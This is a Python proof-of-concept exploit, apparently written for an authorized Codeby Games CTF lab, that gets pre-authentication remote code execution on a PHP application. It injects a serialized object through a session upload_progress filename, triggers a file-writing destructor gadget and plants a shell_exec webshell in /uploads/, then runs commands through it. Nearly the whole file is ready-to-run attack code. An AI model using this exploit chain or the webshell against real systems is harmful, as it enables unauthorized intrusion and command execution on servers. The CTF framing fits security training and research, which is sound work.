#!/usr/bin/env python3
"""
F_ArasakaProm (Codeby Games lab, authorized CTF) — pre-auth RCE.

Chain: session.upload_progress filename injection (php_serialize writer)
       -> /statements/import.php reads session with legacy `php` handler
       -> object injection -> ReportCache::__destruct() file_put_contents
       -> webshell in /uploads/ -> RCE as www-data.

No memory corruption needed: pure session handler mismatch logic bug
(same class as CVE-2026-115560), upload_progress.cleanup=Off makes it
race-free.

Usage:
  python3 poc_upload_pop_rce.py --target http://192.168.2.154 --command id
"""
import argparse
import socket
import sys
import urllib.parse
import urllib.request
import uuid


def send_raw(host, port, data, timeout=20):
    s = socket.create_connection((host, port), timeout=timeout)
    s.sendall(data)
    s.settimeout(timeout)
    resp = b""
    while True:
        try:
            d = s.recv(65536)
            if not d:
                break
            resp += d
        except (socket.timeout, ConnectionResetError):
            break
    s.close()
    return resp


def build_gadget(shell_path, shell_code):
    # ReportCache from /var/www/includes/classes.php:
    #   __destruct() { if (dirty && path && content) file_put_contents(path, content); }
    props = (
        f's:4:"path";s:{len(shell_path)}:"{shell_path}";'
        f's:7:"content";s:{len(shell_code)}:"{shell_code}";'
        f's:5:"dirty";b:1;'
    )
    return f'O:11:"ReportCache":3:{{{props}}}'


def inject(host, port, sid, gadget):
    boundary = "FJDPOP"
    # rfc1867 parser unescapes \" inside the quoted filename parameter,
    # so the serialized gadget survives with real double quotes.
    filename = "x|" + gadget.replace('"', '\\"')
    body = (
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\nx\r\n'
        f"--{boundary}\r\n"
        f'Content-Disposition: form-data; name="f"; filename="{filename}"\r\n'
        f"\r\nZ\r\n"
        f"--{boundary}--\r\n"
    ).encode("latin-1")
    req = (
        f"POST /index.php HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Content-Type: multipart/form-data; boundary={boundary}\r\n"
        f"Content-Length: {len(body)}\r\n"
        f"Cookie: PHPSESSID={sid}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode() + body
    return send_raw(host, port, req)


def trigger(host, port, sid):
    req = (
        f"GET /statements/import.php HTTP/1.1\r\n"
        f"Host: {host}\r\n"
        f"Cookie: PHPSESSID={sid}\r\n"
        f"Connection: close\r\n\r\n"
    ).encode()
    return send_raw(host, port, req)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", default="http://192.168.2.154")
    ap.add_argument("--command", default="id")
    ap.add_argument("--shell-name", default="")
    args = ap.parse_args()

    u = urllib.parse.urlparse(args.target)
    host, port = u.hostname, u.port or 80
    sid = "fjd" + uuid.uuid4().hex[:20]
    name = args.shell_name or ("fjd_" + uuid.uuid4().hex[:8] + ".php")
    shell_path = f"/var/www/html/uploads/{name}"
    shell_code = "<?php echo 'PWN:'; echo shell_exec($_GET['c']); ?>"
    gadget = build_gadget(shell_path, shell_code)

    print(f"[*] SID={sid}")
    print(f"[*] gadget={gadget[:100]}...")
    r1 = inject(host, port, sid, gadget)
    print(f"[1] inject: {r1.splitlines()[0].decode()}")
    r2 = trigger(host, port, sid)
    print(f"[2] trigger import.php: {r2.splitlines()[0].decode()}")

    url = f"{args.target}/uploads/{name}?c=" + urllib.parse.quote(args.command)
    try:
        out = urllib.request.urlopen(url, timeout=20).read().decode("utf-8", "replace")
    except Exception as e:
        print(f"[-] shell not reachable: {e}")
        return 1
    if "PWN:" in out:
        print(f"[+] RCE CONFIRMED -> {url}")
        print(out.split("PWN:", 1)[1].strip())
        return 0
    print(f"[-] unexpected response: {out[:200]!r}")
    return 1


if __name__ == "__main__":
    sys.exit(main())
